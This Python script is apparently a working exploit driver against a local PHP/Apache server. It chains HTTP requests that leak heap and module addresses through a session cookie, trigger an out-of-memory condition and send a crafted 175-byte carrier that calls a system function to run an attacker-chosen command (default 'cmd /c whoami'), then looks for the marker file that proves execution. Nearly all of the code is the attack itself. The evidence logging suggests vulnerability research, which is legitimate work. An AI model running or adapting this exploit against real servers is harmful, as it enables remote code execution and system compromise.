"""Pure-HTTP leak followed by the large-field A2 OOM and 175-byte B2 carrier."""
from __future__ import annotations

import argparse
import collections
import json
import os
import re
import socket
import struct
import subprocess
import sys
import time
import urllib.parse

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.abspath(os.path.join(HERE, ".."))
EVIDENCE = os.path.join(ROOT, "evidence")
sys.path.insert(0, HERE)

import a1_dbg
import a1_tune
import old_exact_ref38
import remote_shape
import run_b1


def module_base_candidates(data):
    groups = collections.Counter()
    for off in range(0, len(data) - 4):
        val = int.from_bytes(data[off:off + 4], "little")
        if (val & 0xffff) == 0xa544:
            base = val - 0x45a544
            if base >= 0x100000 and (base & 0xffff) == 0:
                groups[base] += 1
            continue
        if (val & 0xffff) == 0x01b0:
            base = val - 0x101b0
            if base >= 0x100000 and (base & 0xffff) == 0:
                groups[base] += 1
    return groups


def derive_leak_address(data, base):
    p_dtor = (base + 0x101b0) & 0xffffffff
    for off in range(0, len(data) - 0x30, 4):
        if (u32(data, off + 8) == 0x0a and
                u32(data, off + 12) == 0xfffffff8 and
                u32(data, off + 0x28) == p_dtor):
            ar_data = u32(data, off + 0x10)
            return {
                "ht_off": off,
                "ar_data": ar_data,
                "leak_start": (ar_data + 0x36A4BC0) & 0xffffffff,
            }
    return {}


def derive_a2_h(data, base, leak_addr):
    pointer_bases = collections.Counter()
    for off in range(0, len(data) - 3, 4):
        value = u32(data, off)
        if 0x01000000 <= value < 0x10000000:
            pointer_bases[value & ~0x1fffff] += 1
    leak_chunk = leak_addr.get("leak_start", 0) & ~0x1fffff
    ar_chunk = leak_addr.get("ar_data", 0) & ~0x1fffff
    candidates = [
        (base_value, count) for base_value, count in pointer_bases.items()
        if count >= 10 and base_value not in (leak_chunk, ar_chunk)
    ]
    if not candidates:
        return 0, [], pointer_bases
    previous_chunk = min(base_value for base_value, _ in candidates)
    return previous_chunk + 0x200000 + 0x91408, candidates, pointer_bases


def u32(data, off):
    return struct.unpack_from("<I", data, off)[0]


def send_probe(path="/tid.php", port=8080):
    raw = bytearray()
    try:
        sock = socket.create_connection(("127.0.0.1", port), timeout=20)
        sock.sendall(("GET %s HTTP/1.0\r\nHost: 127.0.0.1\r\n\r\n" % path).encode())
        while True:
            chunk = sock.recv(65536)
            if not chunk:
                break
            raw += chunk
        sock.close()
    except OSError:
        pass
    return bytes(raw)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--tag", default="e94")
    ap.add_argument("--cmd", default="cmd /c whoami>p94")
    ap.add_argument("--a2-fillers", type=int, default=900)
    ap.add_argument("--a2-big", type=int, default=65000000)
    ap.add_argument("--secs", type=float, default=80.0)
    ap.add_argument("--use-leak-h", action="store_true")
    ap.add_argument("--no-debugger", action="store_true")
    ap.add_argument("--h-base", default="",
                    help="override candidate 2MB chunk base (hex), for calibration")
    args = ap.parse_args()

    aa = argparse.Namespace(
        parts=1375, depth=64, key_pad=90, fillers=14, big=198, big_len=8000,
        big2=0, big2_len=100000, burners=21, burner_len=4000,
        fs10=36, fs10_len=90, fs9=0, fs9_len=79, d9=0, d9_len=65,
        early_d9=0, early_d9_len=65, early_f5=0, early_f5_len=30,
        progress_len=4000, d6=73, d6_len=35, d10=0, d10_len=78, tail=0,
        tail_len=35, tail_long=0, drain=0, drain_len=7,
        file_after_drain=False, tail_long_len=8000, reorder=True,
        path="/test.php?q0000000=v&q0000001=v&q0000002=v&q0000003=v&q0000004=v",
    )
    ba = argparse.Namespace(
        fields=0, vlen=16, gcount=0, gpages=511, id_page=0xa5,
        id_off=0xe70, fake_len=0xF0000, mod_page=0, mod_off=0,
        fill_mode="zero", valid_id=False, tight=False, data_start=0x1010,
        no_trunc=False, tight_extra=0x20, forge_every_page=True, fake_rc=0,
        g_split=0, xfields=400, xdepth=12, x_after_g=-1,
        file_pos="none", prepad=0, prepad_len=20, postpad=0, postpad_len=20,
        sid_pos="early", sid="s", progress_pos="first", b1_path="/blank.php",
        b1_query="", b1_port=8080, zval_hex="", gspec="511x14,400,511",
        bigfields=[], post_progress_big=[], forge=0, forge_field=-1,
        prog_val=b"pwn",
    )

    remote_shape.set_ini({
        "session.use_strict_mode": "0", "memory_limit": "128M",
        "post_max_size": "8M", "upload_max_filesize": "2M",
        "max_input_vars": "1000", "session.name": "PHPSESSID",
        "session.sid_length": "26", "session.upload_progress.enabled": "1",
        "session.sid_bits_per_character": "5", "session.save_path": "",
    })
    remote_shape.stop_httpd()
    if not remote_shape.start_httpd():
        print("START_FAIL", flush=True)
        return 2
    child = remote_shape.child_pid()
    print("CHILD", child, flush=True)
    time.sleep(1.0)

    log_path = os.path.join(HERE, args.tag + ".out.txt")
    raw_b_path = os.path.join(EVIDENCE, args.tag + "_pure_http.raw")
    leak_path = os.path.join(EVIDENCE, args.tag + "_cookie.bin")
    log_file = None
    if not args.no_debugger:
        try:
            os.remove(log_path)
        except OSError:
            pass
        log_file = open(log_path, "wb")

    try:
        dbg = None
        if not args.no_debugger:
            dbg = subprocess.Popen(
                [sys.executable, os.path.join(HERE, "dbg_rearm.py"),
                 str(child), str(args.secs)],
                stdout=log_file, stderr=subprocess.STDOUT,
            )
            time.sleep(2.0)

        def stop_dbg():
            if dbg is not None:
                dbg.kill()

        body_a = a1_tune.build(aa)
        t0 = time.time()
        raw_a = a1_dbg.send(body_a, aa.path, port=8080, chunked=True)
        print("A1 RESP", len(raw_a), round(time.time() - t0, 2),
              raw_a[:60], flush=True)
        time.sleep(1.0)

        body_b1, _ = run_b1.build_b1(ba)
        raw_b1 = run_b1.send_b1(ba, body_b1, path="/blank.php", port=8080)
        print("B1 RESP", len(raw_b1), raw_b1[:100], flush=True)
        open(raw_b_path, "wb").write(raw_b1)
        match = re.search(rb"Set-Cookie:\s*PHPSESSID=([^;\r\n]*)", raw_b1, re.I)
        if not match:
            print("NO_COOKIE", flush=True)
            stop_dbg()
            return 2
        leak = urllib.parse.unquote_to_bytes(match.group(1))
        open(leak_path, "wb").write(leak)
        bases = module_base_candidates(leak)
        if not bases:
            print("NO_BASE", flush=True)
            stop_dbg()
            return 2
        base, base_hits = bases.most_common(1)[0]
        leak_addr = derive_leak_address(leak, base)
        print("LEAK base=0x%x hits=%d %s" %
              (base, base_hits, json.dumps(leak_addr)), flush=True)
        candidate_h, candidate_bases, pointer_bases = derive_a2_h(
            leak, base, leak_addr,
        )
        print("CAND_H=0x%x CAND_BASES=%s PTR_BASES=%s" % (
            candidate_h,
            [(hex(value), count) for value, count in sorted(candidate_bases)],
            [(hex(value), count) for value, count in pointer_bases.most_common(16)],
        ), flush=True)
        if args.h_base:
            candidate_h = (int(args.h_base, 0) + 0x200000 + 0x91408) & 0xffffffff
            print("H_BASE_OVERRIDE=0x%x CAND_H=0x%x" %
                  (int(args.h_base, 0), candidate_h), flush=True)
        if args.no_debugger and not candidate_h:
            print("NO_CANDIDATE_H", flush=True)
            return 2
        before_a2 = os.path.getsize(log_path) if dbg is not None else 0

        sid = b"stagesid0123456789abcdefgh"
        t0 = time.time()
        raw_a2 = old_exact_ref38.producer(
            "/test.php", b"PHPSESSID", sid, args.a2_big, args.a2_fillers,
        )
        print("A2 RESP", len(raw_a2), round(time.time() - t0, 2),
              raw_a2[:100], flush=True)
        if dbg is not None:
            tail = ""
            for _ in range(100):
                time.sleep(0.2)
                with open(log_path, "rb") as handle:
                    handle.seek(before_a2)
                    tail = handle.read().decode("latin1", "replace")
                if re.search(r"OOM#\d+", tail):
                    break
            if not re.search(r"OOM#\d+", tail):
                print("A2_NO_OOM", tail[-2000:], flush=True)
                stop_dbg()
                return 2
            e8_values = re.findall(r"^   E8=0x([0-9a-fA-F]+) t=10", tail, re.M)
            chunks = re.findall(r"main_chunk=0x([0-9a-fA-F]+)", tail)
            if not e8_values:
                print("A2_NO_E8", tail[-3000:], flush=True)
                stop_dbg()
                return 2
            e8 = int(e8_values[-1], 16)
            main_chunk = int(chunks[-1], 16) if chunks else 0
        else:
            time.sleep(0.5)
            main_chunk = (candidate_h - 0x91408) & 0xffffffff
            e8 = candidate_h
        ref_off = ((e8 & 0xfff) - 0x10) % 0xc0
        s_value = (e8 - ref_off) & 0xffffffff
        if (args.use_leak_h or args.no_debugger) and candidate_h:
            e8 = candidate_h
            ref_off = ((e8 & 0xfff) - 0x10) % 0xc0
            s_value = (e8 - ref_off) & 0xffffffff
        zif = (base + 0x1C9050) & 0xffffffff
        print("A2 H=0x%x chunk=0x%x off=0x%x ref_off=0x%x S=0x%x ZIF=0x%x" %
              (e8, main_chunk, e8 - main_chunk, ref_off, s_value, zif), flush=True)
        if leak_addr:
            x = leak_addr.get("leak_start", 0)
            print("RELATION H-leak_start=0x%x H-arData=0x%x" %
                  ((e8 - x) & 0xffffffff, (e8 - leak_addr["ar_data"]) & 0xffffffff),
                  flush=True)
            pointer_bases = collections.Counter()
            for off in range(0, len(leak) - 3, 4):
                value = u32(leak, off)
                if 0x01000000 <= value < 0x7fff0000:
                    pointer_bases[value & ~0x1fffff] += 1
            print("PTR_BASES", [
                [hex(value), count] for value, count in pointer_bases.most_common(16)
            ], flush=True)
            occurrences = []
            for off in range(0, len(leak) - 3, 4):
                if u32(leak, off) == main_chunk:
                    occurrences.append(off)
            print("MAIN_CHUNK_IN_LEAK", occurrences[:20], flush=True)

        cmd_bytes = args.cmd.encode("ascii")
        ref_end = ref_off + 20
        cmd_start = 0x80
        cmd_end = cmd_start + len(cmd_bytes)
        if cmd_end > 0xAF or ref_end > 0xAF or (
                ref_off < cmd_end and ref_end > cmd_start):
            print(
                "CARRIER_BAD ref_off=0x%x cmd_len=%d: fake zend_reference "
                "overlaps cmd bytes or exceeds 175B; rerun for a new A2_H "
                "alignment" % (ref_off, len(cmd_bytes)),
                flush=True,
            )
            stop_dbg()
            return 2
        carrier = old_exact_ref38.make_carrier(
            s_value, zif, cmd_bytes, ref_off,
        )
        raw_b2 = old_exact_ref38.consumer(
            "/test.php", b"PHPSESSID", sid, carrier, 4000,
        )
        print("B2 RESP", len(raw_b2), raw_b2[:160], flush=True)
        time.sleep(3.0)
        if dbg is not None:
            try:
                dbg.wait(timeout=args.secs + 8)
            except subprocess.TimeoutExpired:
                dbg.kill()
    finally:
        if log_file is not None:
            log_file.close()

    if log_file is not None and os.path.exists(log_path) and os.path.getsize(log_path):
        text = open(log_path, "rb").read().decode("latin1", "replace")
        for pattern in (
            r"OOM#1.*", r"ZIF_SYSTEM.*", r"PHP_EXEC_EX.*", r"EXC code=.*",
        ):
            for line in re.findall(pattern, text)[-3:]:
                print("HIT", line[:400], flush=True)
    marker_name = args.cmd.split(">")[-1] if ">" in args.cmd else ""
    if marker_name:
        for directory in (
            old_exact_ref38.APACHE,
            os.path.join(old_exact_ref38.APACHE, "bin"),
            os.path.join(old_exact_ref38.APACHE, "htdocs"),
            old_exact_ref38.ROOT,
        ):
            marker = os.path.join(directory, marker_name)
            if os.path.exists(marker):
                print("MARKER", marker, open(marker, "rb").read(), flush=True)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
